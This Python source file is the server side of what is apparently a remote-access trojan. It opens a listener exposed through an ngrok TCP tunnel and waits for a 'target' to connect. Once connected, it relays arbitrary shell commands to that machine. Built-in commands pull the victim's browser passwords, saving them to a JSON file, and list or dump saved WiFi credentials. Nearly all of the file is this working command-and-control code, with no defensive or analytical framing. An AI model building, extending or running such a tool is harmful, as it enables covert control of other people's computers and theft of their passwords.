from ..Base import TCPBase, console
from .Utils import *
from colorama import Fore
from typing import Literal, Tuple, NoReturn
from werkzeug.utils import secure_filename
import socket
import json
import sys
import os
import readline

try:
    from pyngrok import ngrok
    # Change as needed (Usually config file exists in "/home/username/" directory)
    # NGROK_CONFIG_FILE = os.path.join(os.environ['USERPROFILE'], '.ngrok2', 'ngrok.yml')
    NGROK_CONFIG_FILE = os.path.join(os.environ["LOCALAPPDATA"], "ngrok", "ngrok.yml")
    PYNGROK_CONFIG = ngrok.PyngrokConfig(config_path=NGROK_CONFIG_FILE)
except ImportError:
    if "-c" not in sys.argv and "--client" not in sys.argv:
        print(
            f"{Fore.RED}Pyngrok module not found. Please install it using 'pip install pyngrok' command."
        )

readline.set_completer(autoComplete)
readline.parse_and_bind("tab: complete")

__all__ = ["Server"]


class Server(TCPBase):
    def __init__(self, IP: str, PORT: int | str) -> None:
        super().__init__(IP, PORT)
        self.__current_dir: str = "~"
        self.__hostname: str = ""
        self.__username: str = ""

    def listen(self) -> None:
        try:
            self.socket.bind((self.IP, self.PORT))
            # Tunnelling
            public_url = ngrok.connect(self.PORT, "tcp", pyngrok_config=PYNGROK_CONFIG)
            sys.stdout.write(
                console.log(
                    "*",
                    "Connected Successful",
                    f"""    {self.IP}:{self.PORT}\n    tcp://{self.IP}:{self.PORT}\n    {public_url.public_url}""",
                )
            )
            self.socket.listen(1)
            client, address = self.socket.accept()

            response = client.recv(1024).decode()
            if response and response.strip().startswith("x-t"):
                obj = json.loads(response.removeprefix("x-t"))
                self.__current_dir = obj.get("pwd", "~")
                self.__hostname = obj.get("hostname", "No Hostname")
                self.__username = obj.get("username", "No User")

            sys.stdout.write(
                console.log(
                    "*", "Connection Accepted", f"""    -> {address[0]}:{address[1]}"""
                )
            )
            self.__handleCommand(client, address)
        except ConnectionRefusedError:
            self.__logErrorAndExit(
                f"Cannot connect to the Host '{self.IP}:{self.PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__logErrorAndExit(
                f"Cannot connect to the IP '{self.IP}:{self.PORT}'. Connection Aborted",
                "ConnectionAbortedError",
            )
        except ConnectionResetError:
            self.__logErrorAndExit(
                f"Cannot connect to the IP '{self.IP}:{self.PORT}'. Connection Reset",
                "ConnectionResetError",
            )
        except ConnectionError:
            self.__logErrorAndExit(
                f"Cannot connect to the IP '{self.IP}:{self.PORT}'",
                "ConnectionError",
            )
        except Exception as e:
            self.__logErrorAndExit(f"{e}", "Unhandled Error")

    def __handleCommand(
        self, client: socket.socket, address: Tuple[str, int]
    ) -> NoReturn:
        self.terminal_wipe("clear")
        self.styled_print(
            "Execute your Payload commands (type 'Help' to see available commands)."
        )
        print()
        try:
            while True:
                input_string = self.get_prompt_string(
                    self.__username, self.__hostname, self.__current_dir
                )
                command = input(input_string)
                if not len(command) > 0:
                    sys.stdout.write(
                        f"{Fore.CYAN}Empty command doesn't make sense.\n\n"
                    )
                    continue
                status: bool = False
                if (
                    command in SERVER_ONLY_COMMANDS
                    or command.split(" ")[0] in SERVER_ONLY_COMMANDS
                ):
                    status = self.__handleServerOnlyCommands(command, address)
                elif (
                    command in CLIENT_SPECIFIC_COMMANDS
                    or command.split(" ")[0] in CLIENT_SPECIFIC_COMMANDS
                ):
                    status = self.__handleClientSpecificCommands(client, command)
                elif (
                    command in APP_SPECIFIC_COMMANDS
                    or command.split(" ")[0] in APP_SPECIFIC_COMMANDS
                ):
                    status = self.__handleAppSpecificCommands(client, command)
                elif command in UNIVERSAL_COMMANDS:
                    status = self.__handleUniversalCommands(client, command)
                else:
                    status = self.__handleOtherCommands(client, command)
                if not status:
                    sys.stdout.write("\n")
        except KeyboardInterrupt:
            self.close(client)
            print()
            print(self.farewellStatement)
            sys.exit(0)

    def __handleServerOnlyCommands(
        self, command: str, address: Tuple[str, int]
    ) -> Literal[True] | None:
        """This method handles command that are specific to server only.
        These method will not send the command to the client instead it executes
        the command on the server and present response.

        Args:
            command (str): Command that needs to be executed.
            address (Tuple[str, int]): These are the Tuple of IP and PORT of the client.

        Returns:
            Literal[True] | None: This method will return True to specify if extra space is to print to
            give some breathing-spaces to the printed texts.
        """
        lowercased_command = command.lower()

        if lowercased_command == "help":
            self.styled_print(
                "Help command is not available for now.",
                "Command Not Implemented",
                "internal",
            )

        elif lowercased_command in ["cls", "clear", "clean"]:
            self.terminal_wipe(lowercased_command)
            return True

        elif lowercased_command.startswith("target"):
            target_cmd = lowercased_command.removeprefix("target").strip()
            if target_cmd == "endpoint":
                sys.stdout.write(
                    f"{Fore.CYAN}Target is connected with \n{Fore.LIGHTCYAN_EX}    IP -> {address[0]}\n    PORT -> {address[1]}\n"
                )

        elif command.startswith("echo"):
            echo_content = command.removeprefix("echo").lstrip()
            if ">>" in echo_content:
                content, output = echo_content.split(">>")
                if output.strip() != "":
                    with open(output, "a") as file:
                        file.write(content.rstrip())

            elif ">" in echo_content:
                content, output = echo_content.split(">")
                if output.strip() != "":
                    with open(output, "w") as file:
                        file.write(content.rstrip())

            else:
                if echo_content:
                    print(echo_content)

        else:
            self.styled_print(
                "Command not available for now.", "Command not Found", "error"
            )
            return True

    def __handleClientSpecificCommands(
        self, client: socket.socket, command: str
    ) -> Literal[True] | None:
        """
        This method will send the command to the server and process the response from the client
        instead of simply printing to the stdout.

        Args:
            client (socket.socket): socket of the target client.
            command (str): command that is to be sent to the client.

        Returns:
            Literal[True] | None: This method will return True to specify if extra space is to print to
            give some breathing-spaces to the printed texts.
        """
        lowercased_command = command.lower()

        if lowercased_command in ("pwd", "cd"):
            self.send(client, "pwd")
            msg = self.isSuccess(self.read(client))
            if msg:
                sys.stdout.write(f"{Fore.LIGHTCYAN_EX}{msg}\n")

        elif lowercased_command.startswith("cd"):
            self.send(client, command)
            msg = self.isSuccess(self.read(client))
            if msg:
                self.__current_dir = msg

    def __handleAppSpecificCommands(
        self, client: socket.socket, command: str
    ) -> Literal[True] | None:
        """
        This method handles the App Specific Commands. These commands are special commands that perform task
        that are not available in the system by-default.

        Example, command to extract browser password, or running some sploit commands.

        Args:
            client (socket.socket): socket of the target client.
            command (str): command that is to be sent to the client.

        Returns:
            Literal[True] | None: This method will return True to specify if extra space is to print to
            give some breathing-spaces to the printed texts.
        """
        self.send(client, command)

        response = self.read(client, decode=False)
        decoded_response = response.decode("utf-8")
        if not response:
            return

        if command == "Browser-Password":
            input_text = input("\033[1;36mFilename >> ")

            filename, ext = os.path.splitext(input_text.strip())
            fullname = secure_filename(filename + (ext if ext else ".json"))

            if os.path.exists(fullname):
                sys.stdout.write(
                    f"{Fore.RED}Given file already exists. Do you want to overide?\n"
                )
                yn = input(f"\033[1;31mY/n").lower()
                if yn in ["n", "no"]:
                    return

            with open(fullname, "w") as file:
                json.dump(json.loads(response), file, indent=4)
            sys.stdout.write(f"{Fore.CYAN}Password(s) are written to {fullname}\n")

        elif command == "List-WiFi":
            sys.stdout.write(decoded_response + "\n")

        elif command.startswith("Get-WiFi"):
            sys.stdout.write(decoded_response)

    def __handleUniversalCommands(
        self, client: socket.socket, command: str
    ) -> Literal[True] | None:
        """
        This method executes the given commands on both the server and client-side.

        Args:
            client (socket.socket): socket of the target client.
            command (str): command that is to be sent to the client.

        Returns:
            Literal[True] | None: This method will return True to specify if extra space is to print to
            give some breathing-spaces to the printed texts.
        """
        self.send(client, command)
        lowercased_command = command.lower()

        if lowercased_command == "exit":
            self.close(client)
            print(self.farewellStatement)
            sys.exit(0)

    def __handleOtherCommands(
        self, client: socket.socket, command: str
    ) -> Literal[False] | None:
        """
        This method handles command that doesn't fall under any of the above categories.
        These commands that are generally the system command for example, 'dir' or 'cd ~'.

        Args:
            client (socket.socket): socket of the target client.
            command (str): command that is to be sent to the client.

        Returns:
            Literal[True] | None: This method will return True to specify if extra space is to print to
            give some breathing-spaces to the printed texts.
        """
        self.send(client, command)
        response = self.isSuccess(self.read(client), print_onsuccess=True)

    def isSuccess(self, response: str, print_onsuccess: bool = False) -> str | None:
        if response.startswith(MOD_IDENTIFIER["error"]):
            response = response.removeprefix(MOD_IDENTIFIER["error"])
            if print_onsuccess and response.strip():
                sys.stderr.write(response)

        elif response.startswith(MOD_IDENTIFIER["success"]):
            response = response.removeprefix(MOD_IDENTIFIER["success"])
            if print_onsuccess and response.strip():
                sys.stdout.write(response)
            return response

        else:
            if print_onsuccess:
                sys.stdout.write(response)
            return response

    def close(self, client: socket.socket) -> None:
        try:
            client.close()
            self.socket.close()
        except OSError:
            ...

    def __logErrorAndExit(self, message: str, heading: str | None = None) -> None:
        self.styled_print(message, heading, "error")
        self.socket.close()
        sys.exit(1)
